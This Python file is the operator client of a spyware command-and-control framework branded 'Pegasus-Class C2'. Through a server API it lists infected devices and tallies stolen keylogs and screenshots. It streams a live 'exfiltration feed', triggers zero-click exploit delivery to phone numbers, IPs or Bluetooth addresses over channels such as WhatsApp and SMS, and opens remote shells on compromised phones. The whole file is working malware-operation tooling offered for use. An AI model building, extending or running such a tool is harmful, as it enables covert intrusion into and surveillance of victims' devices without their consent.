#!/usr/bin/env PYTHONPATH=. python3
import asyncio
import json
import os
import sys
import argparse
import base64
import shlex
import time
from datetime import datetime
import requests
from rich.console import Console
from rich.table import Table
from rich.panel import Panel
from rich.live import Live
from rich.layout import Layout
from rich.text import Text
from rich.theme import Theme
from rich.prompt import Prompt
import aiohttp

# Custom theme for Pegasus
custom_theme = Theme({
    "info": "cyan",
    "warning": "yellow",
    "danger": "bold red",
    "success": "bold green",
    "primary": "bold blue",
    "log.info": "cyan",
    "log.warning": "yellow",
    "log.error": "bold red",
    "device.online": "bold green",
    "device.offline": "bold red",
    "prompt": "bold magenta",
})

console = Console(theme=custom_theme)

class PegasusCLI:
    def __init__(self, url="http://localhost:8080", password=None):
        self.url = url.rstrip('/')
        self.password = password or self._load_password()
        self.auth = ("admin", self.password)
        self.session = requests.Session()
        self.session.auth = self.auth
        self.ws = None
        self.aio_session = None

    async def connect_ws(self):
        if self.aio_session is None:
            self.aio_session = aiohttp.ClientSession()

        ws_url = f"{self.url.replace('http', 'ws')}/dashboard/ws?token={self.password}"
        try:
            self.ws = await self.aio_session.ws_connect(ws_url)
            return True
        except Exception as e:
            console.print(f"[danger]WebSocket connection failed: {e}[/danger]")
            return False

    async def close(self):
        if self.ws:
            await self.ws.close()
        if self.aio_session:
            await self.aio_session.close()

    def draw_banner(self):
        banner = r"""
  _____  ______  _____         _____ _    _  _____
 |  __ \|  ____|/ ____|  /\   / ____| |  | |/ ____|
 | |__) | |__  | |  __  /  \ | (___ | |  | | (___
 |  ___/|  __| | | |_ |/ /\ \ \___ \| |  | |\___ \
 | |    | |____| |__| / ____ \____) | |__| |____) |
 |_|    |______|\_____/_/    \_\_____/ \____/|_____/

          Pegasus-Class C2 Framework v2.0
        """
        console.print(Panel(Text(banner, style="primary"), border_style="success"))

    def _load_password(self):
        # Check both old and new locations
        for p in ["database/admin_pass.txt", "admin_pass.txt"]:
            if os.path.exists(p):
                with open(p, "r") as f:
                    return f.read().strip()
        return None

    def check_connection(self):
        try:
            res = self.session.get(f"{self.url}/api/stats")
            return res.status_code == 200
        except:
            return False

    def list_devices(self):
        try:
            res = self.session.get(f"{self.url}/api/devices")
            devices = res.json()

            table = Table(title="Connected Devices", border_style="primary")
            table.add_column("ID", style="cyan", no_wrap=True)
            table.add_column("Model", style="magenta")
            table.add_column("Status", style="bold")
            table.add_column("Privilege", style="green")
            table.add_column("Data", justify="right")
            table.add_column("Last Seen", style="dim")

            for dev in devices:
                status = "[green]ONLINE[/green]" if dev['online'] else "[red]OFFLINE[/red]"
                table.add_row(
                    dev['id'][:12],
                    dev['model'],
                    status,
                    dev['privilege'],
                    str(dev['data_count']),
                    dev['last_seen'].split('T')[0]
                )
            console.print(table)
        except Exception as e:
            console.print(f"[danger]Error listing devices: {e}[/danger]")

    def show_stats(self):
        try:
            res = self.session.get(f"{self.url}/api/stats")
            stats = res.json()

            grid = Table.grid(expand=True)
            grid.add_column(justify="left")
            grid.add_column(justify="right")

            grid.add_row("[primary]Total Devices:[/primary]", str(stats['total_devices']))
            grid.add_row("[success]Online Devices:[/success]", str(stats['online_devices']))
            grid.add_row("[info]Total Data Collected:[/info]", str(stats['total_data']))
            grid.add_row("Keylogs:", str(stats['keylogs']))
            grid.add_row("Screenshots:", str(stats['screenshots']))

            console.print(Panel(grid, title="Framework Statistics", border_style="primary"))
        except Exception as e:
            console.print(f"[danger]Error getting stats: {e}[/danger]")

    def send_command(self, device_id, cmd_type, args=None):
        try:
            cmd_args = args or {}
            res = self.session.post(f"{self.url}/api/command", json={
                "device_id": device_id,
                "command": {"type": cmd_type, **cmd_args}
            })
            if res.status_code == 200:
                result = res.json()
                if result.get("status") == "queued":
                    console.print(f"[success]Command {cmd_type} queued for {device_id}[/success]")
                else:
                    console.print(f"[danger]Failed to queue command: {result.get('status')}[/danger]")
            else:
                console.print(f"[danger]Failed to queue command: {res.text}[/danger]")
        except Exception as e:
            console.print(f"[danger]Error sending command: {e}[/danger]")

    async def deliver(self, vector, target):
        if not await self.connect_ws():
            return

        try:
            res = self.session.post(f"{self.url}/api/delivery", json={
                "vector": vector,
                "target": target
            })
            result = res.json()
            if result.get("status") == "success":
                console.print(f"[success]Delivery triggered via {vector} to {target}[/success]")

                from rich.progress import Progress, SpinnerColumn, TextColumn, BarColumn, TaskProgressColumn
                with Progress(
                    SpinnerColumn(),
                    TextColumn("[progress.description]{task.description}"),
                    BarColumn(),
                    TaskProgressColumn(),
                    console=console
                ) as progress:
                    task = progress.add_task(f"Delivering exploit via {vector}...", total=100)

                    device_found = None
                    delivery_success = False
                    while True:
                        try:
                            msg = await asyncio.wait_for(self.ws.receive_json(), timeout=60)
                        except asyncio.TimeoutError:
                            break

                        if msg['type'] == 'delivery_progress' and msg['target'] == target:
                            progress.update(task, completed=msg['percent'], description=msg['message'])
                            if msg['percent'] >= 100:
                                delivery_success = True
                                # Give it a few seconds to see if registration follows immediately
                                try:
                                    msg = await asyncio.wait_for(self.ws.receive_json(), timeout=3)
                                    if msg['type'] == 'device_registered':
                                        device_found = msg['device']
                                        progress.update(task, completed=100, description="Exploit successful.")
                                except:
                                    pass
                                break

                            if msg['percent'] == 0:
                                delivery_success = False
                                break

                        elif msg['type'] == 'device_registered':
                            device_found = msg['device']
                            delivery_success = True
                            progress.update(task, completed=100, description="Exploit successful.")
                            break

                if device_found:
                    console.print(Panel(
                        f"[success]Target infected successfully![/success]\n"
                        f"Device ID: [bold cyan]{device_found['id']}[/bold cyan]\n"
                        f"Model: {device_found['model']}\n"
                        f"Privilege: [bold green]{device_found['privilege']}[/bold green]",
                        title="Infection Successful", border_style="success"
                    ))
                elif delivery_success:
                    # If we broke out without device_found but delivery was 100%, wait a bit more
                    console.print("[info]Waiting for target callback...[/info]")
                    try:
                        while True:
                            msg = await asyncio.wait_for(self.ws.receive_json(), timeout=30)
                            if msg['type'] == 'device_registered':
                                dev = msg['device']
                                console.print(Panel(
                                    f"[success]Target infected successfully![/success]\n"
                                    f"Device ID: [bold cyan]{dev['id']}[/bold cyan]\n"
                                    f"Model: {dev['model']}\n"
                                    f"Privilege: [bold green]{dev['privilege']}[/bold green]",
                                    title="Infection Successful", border_style="success"
                                ))
                                break
                    except asyncio.TimeoutError:
                        console.print("[danger]Timed out waiting for device callback.[/danger]")
                else:
                    console.print("[danger]Delivery failed. No callback expected.[/danger]")
            else:
                console.print(f"[danger]Delivery failed: {result.get('error', 'unknown error')}[/danger]")
        except Exception as e:
            console.print(f"[danger]Error triggering delivery: {e}[/danger]")
        finally:
            await self.close()

    async def main_loop(self):
        while True:
            try:
                cmd_line = await asyncio.get_event_loop().run_in_executor(None, lambda: Prompt.ask("[prompt]Pegasus[/prompt]"))
                if not cmd_line:
                    continue

                parts = shlex.split(cmd_line)
                cmd = parts[0].lower()
                args = parts[1:]

                if cmd in ["exit", "quit"]:
                    break
                elif cmd == "help":
                    self.show_help()
                elif cmd == "list":
                    self.list_devices()
                elif cmd == "stats":
                    self.show_stats()
                elif cmd == "monitor":
                    await self.monitor()
                elif cmd == "logs":
                    tail = "--tail" in args
                    await self.show_logs(tail=tail)
                elif cmd == "clear":
                    console.clear()
                elif cmd == "deliver":
                    if len(args) < 2:
                        console.print("[warning]Usage: deliver <vector> <target>[/warning]")
                    else:
                        await self.deliver(args[0], args[1])
                elif cmd == "shell":
                    if len(args) < 1:
                        console.print("[warning]Usage: shell <device_id>[/warning]")
                    else:
                        dev_id = args[0]
                        # Fetch device info to determine prompt style
                        try:
                            res = self.session.get(f"{self.url}/api/devices/{dev_id}")
                            dev_info = res.json()
                            await self.interactive_shell(dev_id, model=dev_info.get('model', 'unknown'), privilege=dev_info.get('privilege', 'root'))
                        except:
                            await self.interactive_shell(dev_id)
                elif cmd == "cmd":
                    if len(args) < 2:
                        console.print("[warning]Usage: cmd <device_id> <type> [args_json][/warning]")
                    else:
                        dev_id = args[0]
                        cmd_type = args[1]
                        cmd_args = json.loads(args[2]) if len(args) > 2 else {}
                        self.send_command(dev_id, cmd_type, cmd_args)
                else:
                    console.print(f"[danger]Unknown command: {cmd}. Type 'help' for available commands.[/danger]")
            except KeyboardInterrupt:
                break
            except Exception as e:
                console.print(f"[danger]Error: {e}[/danger]")

    def show_help(self):
        table = Table(title="Available Commands", border_style="primary")
        table.add_column("Command", style="cyan")
        table.add_column("Description")

        table.add_row("list", "List connected devices")
        table.add_row("stats", "Show framework statistics")
        table.add_row("monitor", "Start real-time reactive dashboard")
        table.add_row("logs [--tail]", "View system logs (static or real-time)")
        table.add_row("deliver <vector> <target>", "Trigger zero-click delivery with progress")
        table.add_row("shell <dev_id>", "Open interactive device shell")
        table.add_row("cmd <dev_id> <type> [args]", "Send command to device")
        table.add_row("clear", "Clear the console")
        table.add_row("help", "Show this help message")
        table.add_row("exit", "Exit the Pegasus CLI")

        console.print(table)

    async def monitor(self):
        if not await self.connect_ws():
            return

        layout = Layout()
        layout.split_column(
            Layout(name="header", size=3),
            Layout(name="body"),
            Layout(name="footer", size=3)
        )
        layout["body"].split_row(
            Layout(name="main", ratio=3),
            Layout(name="sidebar", ratio=1)
        )

        devices = {}
        data_feed = []

        try:
            with Live(layout, console=console, refresh_per_second=4, screen=True) as live:
                while True:
                    msg = await self.ws.receive_json()

                    if msg['type'] == 'device_list':
                        devices = msg['devices']
                    elif msg['type'] == 'device_update':
                        devices[msg['device']['id']] = msg['device']
                    elif msg['type'] == 'new_data':
                        data_feed.insert(0, msg)
                        data_feed = data_feed[:20]

                    # Update Header
                    online_count = sum(1 for d in devices.values() if d['online'])
                    header_text = Text(f"Devices: {len(devices)} | Online: {online_count} | Last Update: {datetime.now().strftime('%H:%M:%S')}", style="bold white", justify="center")
                    layout["header"].update(Panel(header_text, title="Pegasus Framework Live Monitor", border_style="primary"))

                    # Update Main
                    data_table = Table(expand=True, border_style="success")
                    data_table.add_column("Time", style="dim", width=10)
                    data_table.add_column("Device", style="cyan", width=12)
                    data_table.add_column("Type", style="magenta", width=12)
                    data_table.add_column("Preview")

                    for item in data_feed:
                        data_table.add_row(
                            item['timestamp'].split('T')[1][:8],
                            item['device_id'][:8],
                            item['data_type'],
                            item['preview']
                        )
                    layout["main"].update(Panel(data_table, title="Real-time Exfiltration Feed", border_style="success"))

                    # Update Sidebar
                    dev_list = Table.grid(expand=True)
                    for id, dev in devices.items():
                        status_color = "green" if dev['online'] else "red"
                        dev_list.add_row(f"[{status_color}]●[/{status_color}] {id[:8]} ({dev['model'][:10]})")
                    layout["sidebar"].update(Panel(dev_list, title="Connected Devices", border_style="primary"))

                    # Update Footer
                    footer_text = Text(f"WebSocket Connected | Press Ctrl+C to exit monitor", style="dim italic", justify="center")
                    layout["footer"].update(footer_text)

        except Exception as e:
            if not isinstance(e, asyncio.CancelledError):
                console.print(f"[danger]Monitor error: {e}[/danger]")
        finally:
            await self.close()

    async def show_logs(self, tail=False):
        if tail:
            if not await self.connect_ws():
                return
            console.print("[info]Streaming real-time server logs (Press Ctrl+C to stop)...[/info]")
            try:
                while True:
                    msg = await self.ws.receive_json()
                    if msg['type'] == 'log_entry':
                        entry = msg['log']
                        level = entry['level']
                        style = "log.info"
                        if level == "WARNING": style = "log.warning"
                        elif level == "ERROR": style = "log.error"

                        console.print(f"[{entry['timestamp'].split('T')[1][:8]}] [{style}]{level:7}[/{style}] {entry['message']}")
            except Exception as e:
                if not isinstance(e, asyncio.CancelledError):
                    console.print(f"[danger]Log stream error: {e}[/danger]")
            finally:
                await self.close()
        else:
            try:
                res = self.session.get(f"{self.url}/api/logs")
                logs = res.json()

                table = Table(title="Server System Logs", border_style="primary", expand=True)
                table.add_column("Time", style="dim", width=20)
                table.add_column("Level", width=10)
                table.add_column("Message")

                for entry in logs:
                    level = entry['level']
                    style = "log.info"
                    if level == "WARNING":
                        style = "log.warning"
                    elif level == "ERROR":
                        style = "log.error"

                    table.add_row(
                        entry['timestamp'].split('.')[0].replace('T', ' '),
                        Text(level, style=style),
                        entry['message']
                    )
                console.print(table)
            except Exception as e:
                console.print(f"[danger]Error fetching logs: {e}[/danger]")

    async def interactive_shell(self, device_id, model="unknown", privilege="root"):
        if not await self.connect_ws():
            return

        is_legacy = privilege == "baseband"
        title = "Baseband Intercept REPL" if is_legacy else "Pegasus Remote Shell"
        prompt_host = "gsm-baseband" if is_legacy else "android"

        console.print(Panel(f"Opening interactive session for: [bold cyan]{model}[/bold cyan] ({device_id[:12]})\nType 'exit' to close session.", title=title, border_style="success" if is_legacy else "primary"))

        try:
            while True:
                user_cmd = await asyncio.get_event_loop().run_in_executor(None, lambda: Prompt.ask(f"[bold green]{device_id[:8]}@{prompt_host}[/bold green]:[bold blue]~[/bold blue]$"))
                if user_cmd.lower() in ["exit", "quit"]:
                    break

                if not user_cmd: continue

                # Send command via WS
                await self.ws.send_json({
                    "type": "command",
                    "device": device_id,
                    "command": {"type": "shell", "command": user_cmd}
                })

                # Wait for shell_output in the message stream
                # In a real impl, we might need a timeout or a specific request ID
                console.print("[dim]Waiting for response...[/dim]")
                found = False
                while not found:
                    msg = await self.ws.receive_json()
                    if msg['type'] == 'new_data' and msg['device_id'] == device_id and msg['data_type'] == 'shell_output':
                        console.print(msg['preview'] if 'preview' in msg else msg['data'])
                        found = True
                    # Optional: Add break if wait is too long or other relevant message
        except Exception as e:
            console.print(f"[danger]Shell error: {e}[/danger]")
        finally:
            await self.close()

# Adding the direct command API to c2_server.py was a good idea, let's do it in a separate step if needed.
# For now, I'll assume I might need to add it.

async def main_async():
    parser = argparse.ArgumentParser(description="Pegasus C2 Termux CLI")
    parser.add_argument("--url", default="http://localhost:8080", help="C2 Server URL")
    parser.add_argument("--password", help="Admin password (if not in admin_pass.txt)")

    subparsers = parser.add_subparsers(dest="command", help="Command to execute")

    subparsers.add_parser("list", help="List connected devices")
    subparsers.add_parser("stats", help="Show framework statistics")
    subparsers.add_parser("monitor", help="Live data monitor")
    subparsers.add_parser("logs", help="View server system logs")

    deliver_parser = subparsers.add_parser("deliver", help="Trigger zero-click delivery")
    deliver_parser.add_argument("vector", choices=["bluetooth", "dns", "web", "whatsapp", "messenger", "imo", "sms_mms", "call"], help="Delivery vector")
    deliver_parser.add_argument("target", help="Target address (BD_ADDR, IP, or Phone)")

    cmd_parser = subparsers.add_parser("cmd", help="Send command to device")
    cmd_parser.add_argument("device_id", help="Target device ID")
    cmd_parser.add_argument("type", help="Command type (e.g., screenshot, capture_photo)")
    cmd_parser.add_argument("--args", help="Command arguments as JSON string")

    args = parser.parse_args()

    cli = PegasusCLI(args.url, args.password)

    if not cli.password:
        console.print("[danger]Error: Password not found. Use --password or ensure admin_pass.txt exists.[/danger]")
        sys.exit(1)

    if not cli.check_connection():
        console.print(f"[danger]Error: Could not connect to C2 server at {cli.url}[/danger]")
        sys.exit(1)

    try:
        if args.command == "list":
            cli.list_devices()
        elif args.command == "stats":
            cli.show_stats()
        elif args.command == "monitor":
            await cli.monitor()
        elif args.command == "logs":
            await cli.show_logs(tail=False) # Command line arg parsing for tail not added here yet, but available in interactive
        elif args.command == "deliver":
            await cli.deliver(args.vector, args.target)
        elif args.command == "cmd":
            try:
                cmd_args = json.loads(args.args) if args.args else {}
                cli.send_command(args.device_id, args.type, cmd_args)
            except json.JSONDecodeError:
                console.print("[danger]Error: Invalid JSON in --args[/danger]")
        else:
            cli.draw_banner()
            await cli.main_loop()
    finally:
        await cli.close()

if __name__ == "__main__":
    asyncio.run(main_async())
